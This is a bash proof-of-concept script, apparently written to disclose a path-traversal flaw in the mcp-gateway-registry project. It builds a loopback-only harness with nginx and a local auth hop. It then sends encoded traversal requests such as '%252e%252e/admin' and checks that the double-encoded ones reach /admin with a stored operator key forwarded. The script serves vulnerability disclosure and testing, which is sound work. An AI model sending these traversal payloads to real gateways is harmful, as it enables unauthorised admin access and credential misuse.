#!/usr/bin/env bash
# One-command local proof for MCPGW-GP-01.
# Lab-only: binds 127.0.0.1 only and never contacts a remote target.
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
if [ -z "${REPO_DIR:-}" ]; then
  REPO_DIR=""
  for candidate in \
    "$(cd "$SCRIPT_DIR/../.." && pwd)/mcp-gateway-registry" \
    "$(cd "$SCRIPT_DIR/../../.." 2>/dev/null && pwd)/mcp-gateway-registry"; do
    if [ -f "$candidate/auth_server/server.py" ]; then
      REPO_DIR="$candidate"
      break
    fi
  done
  REPO_DIR="${REPO_DIR:-$(cd "$SCRIPT_DIR/../.." && pwd)/mcp-gateway-registry}"
fi
WORKDIR="${WORKDIR:-/tmp/mcp-gateway-registry-proof}"
TARGET_URL="${TARGET_URL:-https://github.com/agentic-community/mcp-gateway-registry.git}"
TESTED_COMMIT="${TESTED_COMMIT:-426369ac0e3ac118181a105ae951700a4f590005}"
FRONT_PORT="${FRONT_PORT:-18080}"
HOP_PORT="${HOP_PORT:-18081}"
BACKEND_PORT="${BACKEND_PORT:-18082}"
NGINX_BIN="${NGINX_BIN:-}"
PYTHON_BIN="${PYTHON_BIN:-python3}"

mkdir -p "$WORKDIR"

# 1. Target checkout: use the sibling checkout or clone the tested commit.
if [ ! -f "$REPO_DIR/auth_server/server.py" ]; then
  if [ "${AUTO_CLONE:-1}" = "1" ] && command -v git >/dev/null 2>&1; then
    echo "[*] Target checkout missing at $REPO_DIR; cloning into $WORKDIR/target-repo" >&2
    REPO_DIR="$WORKDIR/target-repo"
    if [ ! -d "$REPO_DIR/.git" ]; then
      git clone --quiet "$TARGET_URL" "$REPO_DIR"
    fi
    git -C "$REPO_DIR" checkout --quiet --detach "$TESTED_COMMIT"
  else
    echo "ERROR: target checkout not found at $REPO_DIR" >&2
    echo "Clone https://github.com/agentic-community/mcp-gateway-registry and checkout $TESTED_COMMIT," >&2
    echo "or set REPO_DIR=/path/to/mcp-gateway-registry." >&2
    exit 1
  fi
fi
ACTUAL_COMMIT="unknown"
if command -v git >/dev/null 2>&1 && git -C "$REPO_DIR" rev-parse --git-dir >/dev/null 2>&1; then
  ACTUAL_COMMIT="$(git -C "$REPO_DIR" rev-parse HEAD 2>/dev/null || echo unknown)"
fi
echo "[i] Target: $REPO_DIR (HEAD $ACTUAL_COMMIT)" >&2
if [ "$ACTUAL_COMMIT" != "$TESTED_COMMIT" ]; then
  echo "[!] Note: tested commit is $TESTED_COMMIT; current checkout is $ACTUAL_COMMIT." >&2
fi

# 2. Python packages: use the current interpreter if ready, otherwise create a local venv.
if [ "${FORCE_LOCAL_VENV:-0}" != "1" ] && "$PYTHON_BIN" -c 'import fastapi, uvicorn, httpx, pydantic, jwt' >/dev/null 2>&1; then
  :
else
  if [ ! -x "$WORKDIR/venv/bin/python" ]; then
    echo "[*] Installing Python dependencies in $WORKDIR/venv" >&2
    if command -v uv >/dev/null 2>&1; then
      uv venv --quiet "$WORKDIR/venv"
      uv pip install --quiet --python "$WORKDIR/venv/bin/python" -r "$SCRIPT_DIR/requirements.txt"
    elif "$PYTHON_BIN" -m venv "$WORKDIR/venv" >/dev/null 2>&1; then
      "$WORKDIR/venv/bin/python" -m pip install --quiet -r "$SCRIPT_DIR/requirements.txt"
    else
      echo "ERROR: Python packages are missing and no local venv could be created." >&2
      echo "Install requirements from $SCRIPT_DIR/requirements.txt." >&2
      exit 1
    fi
  fi
  PYTHON_BIN="$WORKDIR/venv/bin/python"
fi

# 3. Check the three loopback ports before starting anything.
if ! "$PYTHON_BIN" - "$FRONT_PORT" "$HOP_PORT" "$BACKEND_PORT" <<'PY'
import socket, sys
ports = [int(x) for x in sys.argv[1:]]
if len(set(ports)) != len(ports):
    print(f"ERROR: ports must be different: {ports}", file=sys.stderr)
    sys.exit(1)
for port in ports:
    sock = socket.socket()
    sock.settimeout(0.2)
    try:
        if sock.connect_ex(("127.0.0.1", port)) == 0:
            print(f"ERROR: 127.0.0.1:{port} is already in use. Stop that process or set FRONT_PORT/HOP_PORT/BACKEND_PORT.", file=sys.stderr)
            sys.exit(1)
    finally:
        sock.close()
PY
then
  exit 1
fi

# 4. Build the harness from the real target helpers.
"$PYTHON_BIN" "$SCRIPT_DIR/make_harness.py" \
  --repo "$REPO_DIR" --workdir "$WORKDIR" \
  --front-port "$FRONT_PORT" --hop-port "$HOP_PORT" --backend-port "$BACKEND_PORT" >/dev/null

# 5. nginx: use system nginx, a cached copy, or download the Ubuntu package locally.
if [ -z "$NGINX_BIN" ]; then
  if command -v nginx >/dev/null 2>&1; then
    NGINX_BIN="$(command -v nginx)"
  elif [ -x "$WORKDIR/nginxroot/usr/sbin/nginx" ]; then
    NGINX_BIN="$WORKDIR/nginxroot/usr/sbin/nginx"
  else
    if ! command -v apt-get >/dev/null 2>&1 || ! command -v dpkg-deb >/dev/null 2>&1; then
      echo "ERROR: nginx is missing and apt-get/dpkg-deb are not available." >&2
      echo "Set NGINX_BIN=/path/to/nginx and rerun." >&2
      exit 1
    fi
    echo "[*] nginx missing; downloading Ubuntu package locally (no root)" >&2
    mkdir -p "$WORKDIR/nginx-download" "$WORKDIR/nginxroot"
    rm -f "$WORKDIR/nginx-download"/nginx*.deb
    (cd "$WORKDIR/nginx-download" && apt-get download nginx >/dev/null 2>&1 && dpkg-deb -x nginx*.deb "$WORKDIR/nginxroot")
    NGINX_BIN="$WORKDIR/nginxroot/usr/sbin/nginx"
  fi
fi
"$NGINX_BIN" -v >/dev/null 2>&1 || { echo "ERROR: nginx binary failed: $NGINX_BIN" >&2; exit 1; }
echo "[i] nginx: $("$NGINX_BIN" -v 2>&1)" >&2

cd "$WORKDIR"
rm -f front-access.log front-error.log backend-access.log backend-error.log hop.log hop-records.jsonl \
      front-nginx.pid backend-nginx.pid hop-stdout.log backend-stdout.log front-stdout.log proof-output.txt
FRONT_PID=""; BACKEND_PID=""; HOP_PID=""
cleanup() {
  set +e
  for pid in "$FRONT_PID" "$BACKEND_PID" "$HOP_PID"; do
    [ -n "$pid" ] || continue
    kill "$pid" 2>/dev/null || true
  done
  for pid in "$FRONT_PID" "$BACKEND_PID" "$HOP_PID"; do
    [ -n "$pid" ] || continue
    wait "$pid" 2>/dev/null || true
  done
}
trap cleanup EXIT

# 6. Start the local auth hop and both nginx instances.
"$PYTHON_BIN" hop_app.py > hop-stdout.log 2>&1 &
HOP_PID=$!
for _ in $(seq 1 60); do
  curl -fsS "http://127.0.0.1:$HOP_PORT/proof/last" >/dev/null 2>&1 && break
  sleep 0.2
done
if ! kill -0 "$HOP_PID" 2>/dev/null; then
  echo "ERROR: local auth hop failed to start:" >&2
  cat hop-stdout.log >&2
  exit 1
fi
"$NGINX_BIN" -p "$WORKDIR" -c "$WORKDIR/backend.conf" -e "$WORKDIR/backend-error.log" -g 'daemon off;' > backend-stdout.log 2>&1 &
BACKEND_PID=$!
"$NGINX_BIN" -p "$WORKDIR" -c "$WORKDIR/front.conf" -e "$WORKDIR/front-error.log" -g 'daemon off;' > front-stdout.log 2>&1 &
FRONT_PID=$!
sleep 0.4

# 7. Send raw requests (no client-side path normalization).
"$PYTHON_BIN" - "$FRONT_PORT" <<'PY' > proof-output.txt
import socket, sys
FRONT_PORT = int(sys.argv[1])

def raw_get(path):
    sock = socket.create_connection(('127.0.0.1', FRONT_PORT), timeout=5)
    req = (
        f"GET {path} HTTP/1.1\r\n"
        "Host: gateway.local\r\n"
        "Authorization: Bearer USER-GATEWAY-TOKEN\r\n"
        "Accept: application/json\r\n"
        "Connection: close\r\n\r\n"
    ).encode('ascii')
    sock.sendall(req)
    data = b''
    while True:
        chunk = sock.recv(65536)
        if not chunk:
            break
        data += chunk
    sock.close()
    return data.decode('utf-8', 'replace')

cases = [
    ('baseline',       '/gateway/skill/proxy-demo/reports'),
    ('literal-dot',    '/gateway/skill/proxy-demo/../admin'),
    ('single-encoded', '/gateway/skill/proxy-demo/%2e%2e/admin'),
    ('double-encoded', '/gateway/skill/proxy-demo/%252e%252e/admin'),
    ('mixed-double',   '/gateway/skill/proxy-demo/%252E%252E/admin'),
    ('triple-encoded', '/gateway/skill/proxy-demo/%25252e%25252e/admin'),
]
for name, path in cases:
    print('=' * 70)
    print(f'CASE {name}: GET {path}')
    resp = raw_get(path)
    print('\n'.join(resp.splitlines()[:20]))
PY
{
  echo '===== HOP RECORDS ====='
  cat hop-records.jsonl 2>/dev/null || true
  echo '===== BACKEND ACCESS LOG ====='
  cat backend-access.log 2>/dev/null || true
  echo '===== FRONT ACCESS LOG ====='
  cat front-access.log 2>/dev/null || true
  echo '===== HOP STDOUT ====='
  cat hop-stdout.log 2>/dev/null || true
} >> proof-output.txt

cat proof-output.txt

# 8. Check the expected result automatically.
"$PYTHON_BIN" - "$WORKDIR" <<'PY'
import json, pathlib, sys
work = pathlib.Path(sys.argv[1])
out = (work / "proof-output.txt").read_text()
records = []
for line in (work / "hop-records.jsonl").read_text().splitlines():
    if line.strip():
        records.append(json.loads(line))
front_log = (work / "front-access.log").read_text()
backend_log = (work / "backend-access.log").read_text()
exploit = [r for r in records if r.get("entity_path", "").lower().endswith("/%2e%2e/admin")]

def front_status(path, code):
    return any(f'"GET {path} HTTP/1.1" {code} ' in line for line in front_log.splitlines())

checks = {
    "baseline reaches /v1": "V1_REACHED uri=/v1/reports raw=/v1/reports?fixed=operator" in out,
    "literal dot rejected at front": front_status("/gateway/skill/proxy-demo/../admin", 404),
    "single-encoded dot rejected at front": front_status("/gateway/skill/proxy-demo/%2e%2e/admin", 404),
    "double-encoded reaches /admin": "ADMIN_REACHED uri=/admin raw=/v1/%2e%2e/admin?fixed=operator" in out,
    "mixed-case double reaches /admin": "ADMIN_REACHED uri=/admin raw=/v1/%2E%2E/admin?fixed=operator" in out,
    "triple-encoded does not escape": "V1_REACHED uri=/v1/%2e%2e/admin raw=/v1/%252e%252e/admin?fixed=operator" in out,
    "operator credential forwarded to escaped path": bool(exploit) and all(
        r.get("forwarded_authorization") == "Bearer OPERATOR-SECRET-KEY" for r in exploit
    ),
    "backend log shows /admin with operator key": 'uri=/admin' in backend_log and 'auth="Bearer OPERATOR-SECRET-KEY"' in backend_log,
}
failed = [name for name, ok in checks.items() if not ok]
if failed:
    print("[-] PROOF FAILED: " + "; ".join(failed), file=sys.stderr)
    sys.exit(1)
print(f"[+] PROOF OK: {len(exploit)} escaped request(s) reached /admin with the stored operator credential.")
print(f"[+] Output saved in {work}")
PY
